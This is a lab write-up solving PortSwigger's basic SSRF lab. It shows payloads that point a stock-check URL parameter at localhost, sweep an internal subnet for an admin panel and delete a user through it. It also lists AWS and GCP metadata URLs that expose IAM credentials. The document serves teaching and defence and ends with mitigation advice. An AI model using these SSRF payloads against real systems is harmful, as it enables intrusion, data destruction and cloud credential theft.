# 07 — SSRF Against Internal Service

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Lab** | Basic SSRF against another back-end system |
| **Category** | Server-Side Request Forgery (SSRF) |
| **Difficulty** | 🟡 Practitioner |
| **OWASP** | A10:2021 — Server-Side Request Forgery |
| **Date** | May 2026 |

---

## What This Lab Teaches

SSRF allows an attacker to cause the server to make HTTP requests to unintended locations — including internal services, cloud metadata endpoints, and backend systems not exposed to the internet. This lab demonstrates using SSRF to reach an internal admin panel.

---

## Lab Overview

The application has a stock check feature that fetches product availability data from an internal API:

```
POST /product/stock
stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

The `stockApi` parameter contains a URL that the server fetches — and it accepts user-supplied input without validation.

---

## Reconnaissance

1. Intercepted the stock check request in Burp Suite
2. Observed the `stockApi` parameter containing a full URL
3. Modified the URL to `http://localhost/` — server returned the application homepage
4. Confirmed: the server fetches user-supplied URLs — SSRF is present

---

## Exploitation

### Step 1 — Scan internal network for admin panel
The lab hints that an admin interface exists at `192.168.0.x:8080`. Used Burp Intruder to scan the subnet:

```
stockApi=http://192.168.0.§1§:8080/admin
```

Payload: Numbers 1–255

**Result:** `192.168.0.68` returned a 200 response — admin panel found on internal host.

### Step 2 — Access the admin panel via SSRF
```
stockApi=http://192.168.0.68:8080/admin
```

Response: Internal admin panel HTML returned — user management visible.

### Step 3 — Delete target user via SSRF
```
stockApi=http://192.168.0.68:8080/admin/delete?username=carlos
```

User deleted — lab solved ✅

---

## Why SSRF Is Critical in Cloud Environments

Cloud platforms (AWS, GCP, Azure) expose metadata endpoints at well-known internal IPs:
```
http://169.254.169.254/latest/meta-data/         (AWS)
http://metadata.google.internal/computeMetadata/ (GCP)
```

These endpoints return instance metadata including **IAM credentials** — giving an attacker full cloud account access via a single SSRF vulnerability.

---

## Key Takeaway

> Never let user-supplied input control the URL of a server-side HTTP request. Validate and allowlist acceptable URL destinations. Block all requests to private IP ranges and cloud metadata endpoints.

---

## References
- [PortSwigger — SSRF](https://portswigger.net/web-security/ssrf)
- [OWASP — A10:2021 SSRF](https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/)
